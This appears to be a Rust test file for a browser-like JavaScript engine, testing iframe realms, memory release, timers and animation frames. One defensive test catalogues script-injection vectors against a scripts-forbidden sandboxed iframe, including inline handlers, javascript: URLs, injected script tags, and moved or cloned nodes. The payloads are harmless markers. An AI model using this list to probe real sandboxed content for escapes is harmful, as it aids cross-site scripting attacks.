    w.call("__lily_load", &PAGE.replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true"));
    w.call("__lily_run", "");
    let script = include_str!("tests/realm_collections.js");
    assert_eq!(settle(&w, &format!("return await {}();", script[script.find("(async").unwrap()..].trim_end())), r#""27780 checks, 0 wrong""#);
}

/// An iframe inside an iframe is freed once it left the document, as one of the page's: the realm of the iframe around it
/// takes its hooks' own WeakRefs out of the world's weak lists (086-frames.js's sameWeakLists), Sets of the page's realm.
#[test]
fn a_removed_iframe_inside_an_iframe_is_freed() {
    let w = World::new();
    w.call("__lily_load", &PAGE.replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true"));
    w.call("__lily_run", "");
    // (Each step lets the iframe's load come: its page is kept until then, removed or not.)
    let put = |name: &str, inside: &str| {
        let put = format!(
            "globalThis.{name} = {inside}.createElement('iframe'); {name}.srcdoc = '<p>x'; {inside}.body.append({name});
             await new Promise((r) => setTimeout(r, 60)); return typeof {name}.contentWindow.Function;"
        );
        assert_eq!(settle(&w, &put), r#""function""#);
    };
    let take_out = || assert_eq!(settle(&w, "inner.remove(); inner = null; await new Promise((r) => setTimeout(r, 60)); return 'out';"), r#""out""#);
    put("outer", "document");
    // (One put in and taken out first: what the first of them makes for good is not counted.)
    put("inner", "outer.contentDocument");
    take_out();
    let (contexts, bytes) = realms_and_bytes(&w);
    put("inner", "outer.contentDocument");
    let (contexts_with, bytes_with) = realms_and_bytes(&w);
    take_out();
    let (contexts_after, bytes_after) = realms_and_bytes(&w);
    if cfg!(feature = "v8") {
        assert_eq!((contexts_with, contexts_after), (contexts + 1.0, contexts), "its realm made, then freed");
    } else {
        assert!(bytes_with > bytes + (1 << 20), "its realm made: {bytes} bytes, {bytes_with} with it");
        assert!(bytes_after < bytes + (bytes_with - bytes) / 2, "its realm freed: {bytes} bytes, {bytes_with} with it, {bytes_after} after");
    }
}

/// A measure, not a test: a Map of 100,000 keys, half numbers and half strings, filled then read whole, MAP_ROUNDS times.
#[test]
#[ignore = "a measure"]
fn cost_of_a_map_of_100_000_keys() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let rounds: u32 = std::env::var("MAP_ROUNDS").ok().and_then(|r| r.parse().ok()).unwrap_or(10);
    let found = w.eval(&format!(
        "const keys = Array.from({{ length: 100000 }}, (_, i) => i % 2 ? 'key ' + i : i); let found = 0;
         for (let r = 0; r < {rounds}; r++) {{ const m = new Map(); for (const k of keys) m.set(k, r); for (const k of keys) if (m.get(k) === r) found++; }} found"
    ));
    assert_eq!(found, (100_000 * rounds).to_string());
}

/// An iframe whose sandbox gives no scripts, filled by the page around it, which may: a mail reader's way to show a letter it does not
/// trust. Nothing put there is a script, however it comes, nor where it is moved to next; what the page itself listens to there it
/// hears. (Before, an `onerror` of the letter ran as the reader's page. unbound-electron's test/no-scripts.test.cjs has the whole table.)
#[test]
fn security_nothing_runs_in_an_iframe_whose_sandbox_gives_no_scripts() {
    for frame_scripts in [false, true] {
        // (Some forty iframes' realms.)
        let w = World::with_memory(512 << 20);
        w.call("__lily_load", &if frame_scripts { PAGE.replace("\"name\":\"frame\"", "\"name\":\"frame\",\"frameScripts\":true") } else { PAGE.to_owned() });
        w.call("__lily_run", "");
        let ran = |sandbox: &str| {
            settle(
                &w,
                &format!(
                    r#"globalThis.ran = [];
                    const R = (name) => `top.ran.push('${{name}}')`, press = (e) => e.dispatchEvent(new MouseEvent('click', {{ bubbles: true, cancelable: true }}));
                    // (One within another has a document for its page only where the host has it: elsewhere, one of nobody's.)
                    const iframe = (into = document.body, sandbox = {sandbox:?}) => {{ const f = into.ownerDocument.createElement('iframe'); if (sandbox !== null) f.setAttribute('sandbox', sandbox); into.append(f); return f.contentDocument || document.implementation.createHTMLDocument(); }};
                    const button = (name) => {{ const b = document.createElement('button'); b.setAttribute('onclick', R(name)); return b; }};
                    const markup = (name) => `<button onclick="${{R(name)}}">b</button>`;
                    {{ const d = iframe(); d.body.innerHTML = markup('markup'); press(d.body.firstChild); }}
                    {{ const d = iframe(); d.body.innerHTML = `<p onclick="${{R('around')}}"><b>b</b></p>`; press(d.body.firstChild.firstChild); }}
                    {{ const d = iframe(), b = d.createElement('button'); b.setAttribute('onclick', R('set')); d.body.append(b); press(b); }}
                    {{ const d = iframe(), t = document.createElement('template'); t.innerHTML = markup('template'); d.body.append(t.content); press(d.body.firstChild); }}
                    {{ const d = iframe(), t = document.createElement('template'); t.innerHTML = markup('imported'); d.body.append(d.importNode(t.content, true)); press(d.body.firstChild); }}
                    {{ const d = iframe(), b = button('moved in'); document.body.append(b); d.body.append(b); press(b); }}
                    {{ const d = iframe(); d.body.append(button('cloned').cloneNode(true)); press(d.body.firstChild); }}
                    {{ const d = iframe(); d.body.innerHTML = markup('moved out'); const b = d.body.firstChild; document.body.append(b); press(b); b.remove(); }}
                    {{ const d = iframe(); d.body.innerHTML = markup('read, moved out'); const b = d.body.firstChild; void b.onclick; document.body.append(b); press(b); b.remove(); }}
                    {{ const d = iframe(); d.body.innerHTML = `<a href="javascript:void(${{R('link')}})">a</a>`; press(d.body.firstChild); }}
                    {{ const d = iframe(), s = d.createElement('script'); s.textContent = R('script'); d.body.append(s); }}
                    {{ const d = iframe(), s = d.createElement('script'); s.textContent = R('script moved out'); d.body.append(s); document.body.append(s); s.remove(); }}
                    {{ const d = iframe(), e = iframe(d.body, null); e.body.innerHTML = markup('inner'); press(e.body.firstChild); }}
                    {{ const d = iframe(), e = iframe(d.body, 'allow-same-origin allow-scripts'); e.body.innerHTML = markup('inner, with scripts'); press(e.body.firstChild); }}
                    {{ const w = iframe().defaultView; w.setTimeout(R('its timer, a text'), 0); w.setTimeout(() => ran.push('its timer, a function'), 0); }}
                    {{ const d = iframe(); d.body.innerHTML = '<iframe src="javascript:void(' + R('inner address').replace(/"/g, '&quot;') + ')"></iframe>'; }}
                    {{ const d = iframe(); d.body.innerHTML = '<b>b</b>'; d.body.firstChild.addEventListener('click', () => ran.push('a listener of the page')); press(d.body.firstChild); }}
                    {{ const d = iframe(); d.body.innerHTML = '<b>b</b>'; d.body.firstChild.onclick = () => ran.push('a handler of the page'); press(d.body.firstChild); }}
                    {{ const d = iframe(), b = button('compiled in the page'); void b.onclick; d.body.append(b); press(b); }}
                    await new Promise((r) => setTimeout(r, 40));
                    document.querySelectorAll('iframe').forEach((f) => f.remove());
                    return ran.sort();"#
                ),
            )
        };
        assert_eq!(ran("allow-same-origin"), r#"["a handler of the page","a listener of the page","compiled in the page"]"#, "frameScripts {frame_scripts}");
        let with = ran("allow-same-origin allow-scripts");
        for name in ["markup", "around", "set", "template", "imported", "moved in", "cloned", "moved out", "read, moved out", "link", "its timer, a text", "its timer, a function", "a listener of the page", "a handler of the page", "compiled in the page"] {
            // (One moved out before anything asked for its handler has none with frameScripts, with scripts or without.)
            assert!(with.contains(&format!("\"{name}\"")) || frame_scripts && name == "moved out", "{name} in {with}, frameScripts {frame_scripts}");
        }
    }
}

/// An about:blank iframe's window has a realm of its own, even with frameScripts off (the host runs an iframe's page
/// elsewhere), as in every browser: its own intrinsics, eval, globals and interfaces over its own document; made the
/// first time a global other than document, parent, top, frames, location, postMessage or length is read, and the
/// window the page held before forwards to it.
#[test]
fn an_iframes_window_has_a_realm_of_its_own() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let before = w.eval(
        "globalThis.f = document.createElement('iframe'); document.body.appendChild(f); globalThis.held = f.contentWindow; \
         [held === f.contentWindow, held.document === f.contentDocument, held.parent === window, held.top === window, held.length, \
          typeof held.postMessage, held.location.href, held.frames === held].join()",
    );
    assert_eq!(before, "true,true,true,true,0,function,about:blank,true");
    let realm = w.eval(
        "const F = held.Function, A = held.Array, cw = f.contentWindow; \
         [F !== Function, held.Object !== Object, A !== Array, held.String !== String, held.eval !== eval, \
          f.contentWindow.Function === F, cw.Array === A, held.Array === A, \
          new A() instanceof A, new A() instanceof Array, Array.isArray(new A()), \
          cw.eval('[] instanceof Array'), cw.eval('[]') instanceof Array, cw.eval('[]') instanceof A, \
          cw.eval('this') === cw, F('return this')() === cw, held.globalThis === cw, held.window === cw, \
          cw.eval('parent') === window, cw.eval('frameElement') === f, cw.eval('document') === f.contentDocument, \
          f.contentDocument.defaultView === cw, cw.document.readyState, cw.location.href, \
          Object.getPrototypeOf(cw) !== Object.getPrototypeOf(window), cw.eval('typeof HTMLElement'), cw.HTMLElement !== HTMLElement, \
          cw.document.createElement('p') instanceof cw.HTMLElement].join()",
    );
    assert_eq!(
        realm,
        "true,true,true,true,true,true,true,true,true,false,true,true,false,true,true,true,true,true,true,true,true,true,complete,about:blank,true,function,true,true"
    );
    // Its globals are its own: a page's global is not its, nor its the page's.
    assert_eq!(
        w.eval("held.mine = 1; f.contentWindow.eval('var own = 2'); [f.contentWindow.mine, cw.eval('mine'), typeof globalThis.mine, typeof globalThis.own, cw.own].join()"),
        "1,1,undefined,undefined,2"
    );
    // As a WindowProxy: never made non-extensible, its prototype not changed.
    assert_eq!(
        w.eval("[Reflect.preventExtensions(held), Object.isExtensible(held), Reflect.setPrototypeOf(held, null), Reflect.setPrototypeOf(held, Object.getPrototypeOf(held)), \
                (() => { try { Object.freeze(held); return 'frozen'; } catch (e) { return e.name; } })()].join()"),
        "false,true,false,true,TypeError"
    );
    // A srcdoc page keeps what it holds (nothing parsed again, its scripts not run here: frameScripts is off).
    w.eval("globalThis.g = document.createElement('iframe'); g.srcdoc = '<p id=x>hi</p><script>parent.ran = true</script>'; document.body.appendChild(g);");
    for t in 0..3 {
        w.call("__lily_pump", &format!("{}", 100 + t * 20));
    }
    assert_eq!(
        w.eval("const p = g.contentDocument.getElementById('x'); const GA = g.contentWindow.Array; \
                [GA !== Array, GA !== A, g.contentWindow.document.getElementById('x') === p, p.textContent, g.contentWindow.location.href, typeof globalThis.ran].join()"),
        "true,true,true,hi,about:srcdoc,undefined"
    );
    // Removed, its realm let go: what the page still holds of it stays itself and still works (its realm's functions
    // included), and its window and document are no longer the iframe's.
    w.eval("globalThis.kept = g.contentDocument.getElementById('x'); globalThis.keptDoc = g.contentDocument; globalThis.keptF = g.contentWindow.Function; g.remove();");
    realms_and_bytes(&w);
    assert_eq!(
        w.eval("[kept.ownerDocument === keptDoc, kept.parentNode.firstChild === kept, keptDoc.getElementById('x') === kept, kept.textContent, \
                keptF('return 6 * 7')(), keptF !== Function, g.contentWindow, g.contentDocument].join()"),
        "true,true,true,hi,42,true,,"
    );
}

/// A page full of iframes it never uses pays no realm for them (their documents, parents, tops, locations, lengths and
/// postMessage read); an iframe's realm is freed once the iframe left the document and nothing holds its window.
#[test]
fn unused_iframes_make_no_realm_and_a_removed_ones_realm_is_freed() {
    let w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    let (contexts, bytes) = realms_and_bytes(&w);
    w.eval(
        "globalThis.many = []; for (let i = 0; i < 200; i++) { const f = document.createElement('iframe'); document.body.appendChild(f); many.push(f); \
         const cw = f.contentWindow; void [cw.document.body, cw.parent, cw.top, cw.frames, cw.location.href, cw.length, cw.postMessage]; }",
    );
    let (contexts200, bytes200) = realms_and_bytes(&w);
    assert_eq!(contexts200, contexts, "no realm made for 200 iframes never used");
    assert!(bytes200 < bytes + (16 << 20), "200 unused iframes: {} -> {} bytes", bytes, bytes200);
    w.eval("for (const f of many) f.remove(); many = null;");
    let (_, bytes_none) = realms_and_bytes(&w);
    // One used, then removed and let go, three times: each gives its realm back.
    // (V8's threads, which all the worlds of the process share, hold it as long as a function of its is to be compiled: under
    // the whole suite, some time.)
    for round in 1..=3 {
        w.eval("globalThis.one = document.createElement('iframe'); document.body.appendChild(one); globalThis.ctor = one.contentWindow.Function; void ctor('return 1')();");
        let (contexts1, bytes1) = realms_and_bytes(&w);
        if cfg!(feature = "v8") {
            assert_eq!(contexts1, contexts + 1.0, "its realm made");
        }
        w.eval("one.remove(); one = null; ctor = null;");
        let most = bytes_none + (bytes1 - bytes_none) / 4;
        let (mut contexts_after, mut bytes_after) = realms_and_bytes(&w);
        for _ in 0..100 {
            if contexts_after == contexts && bytes_after < most {
                break;
            }
            std::thread::sleep(std::time::Duration::from_millis(50));
            (contexts_after, bytes_after) = realms_and_bytes(&w);
        }
        assert_eq!(contexts_after, contexts, "its realm freed ({round})");
        assert!(bytes_after < most, "its realm freed ({round}): {bytes_none} bytes, {bytes1} with it, {bytes_after} after");
    }
}

/// How much memory a world uses is asked twice a second by a window that has a budget: said at once, however many objects its
/// pages made. (QuickJS went through all of them, 5 ms of the thread that draws for an article of Wikipedia.)
#[test]
fn what_a_world_uses_is_said_without_going_through_it() {
    let w = World::new();
    let used = || unsafe { lfjs_memory_used(w.js) };
    let before = used();
    w.eval("globalThis.kept = Array.from({ length: 200000 }, (_, i) => ({ i })); 0");
    let with = used();
    assert!(with > before + 200_000 * 16, "{before}, then {with}");
    let from = std::time::Instant::now();
    for _ in 0..1000 {
        std::hint::black_box(used());
    }
    // (Going through them took some 5 ms a time.)
    assert!(from.elapsed().as_millis() < 1000, "{:?} for a thousand", from.elapsed());
}

/// A film's picture brings the page's animation frame, the first one too, and at a rate that is not the screen's: one each, at its time.
#[test]
fn each_picture_of_a_film_brings_one_animation_frame() {
    for step in [1000.0 / 60.0, 1000.0 / 24.0, 1000.0 / 120.0] {
        let mut w = World::new();
        w.call("__lily_load", PAGE);
        w.call("__lily_run", "");
        w.eval(
            "globalThis.said = []; let first = null;
             const loop = (at) => { first ??= at; said.push(Math.round((at - first) * 10) / 10); requestAnimationFrame(loop); };
             requestAnimationFrame(loop);",
        );
        w.call("__lily_pump", "0");
        for n in 0..5 {
            let now = format!("{:.3}", f64::from(n) * step);
            w.call("__lily_led", &now);
            w.call("__lily_pump", &now);
            w.call("__lily_pump", &now);
            let want: Vec<String> = (0..=n).map(|k| format!("{}", (f64::from(k) * step * 10.0).round() / 10.0)).collect();
            assert_eq!(w.eval("said.join()"), want.join(","), "{step}, picture {n}");
        }
    }
}

/// A film's frame that waits for its page's promise, its clock standing still: the page's next frame and its next timer come at
/// once, one after the other, at the time it is; what comes again and again by itself does not.
#[test]
fn what_a_page_waits_for_comes_while_its_clock_stands_still() {
    let mut w = World::new();
    w.call("__lily_load", PAGE);
    w.call("__lily_run", "");
    w.eval(
        "globalThis.said = []; const t = performance.now();
         const loop = (at) => { said.push('frame ' + (Math.abs(at - t) <= 1)); requestAnimationFrame(loop); };
         requestAnimationFrame(loop);
         setTimeout(() => said.push('timer ' + (Math.abs(performance.now() - t) <= 1)), 5000);
         setInterval(() => said.push('interval'), 1000);",
    );
    w.call("__lily_pump", "0");
    w.eval("said.length = 0");
    for _ in 0..4 {
        w.call("__lily_pump", "0");
    }
    assert_eq!(w.eval("said.join()"), "", "nothing is due");
    for _ in 0..4 {
        assert_eq!(w.call("__lily_hasten", ""), "1");
        w.call("__lily_pump", "0");
    }
    assert_eq!(w.eval("said.join()"), "frame true,timer true,frame true,frame true");
    // (And the clock goes on as it did.)
    w.call("__lily_pump", "1100");
    assert!(w.eval("said.join()").contains("interval"));
}
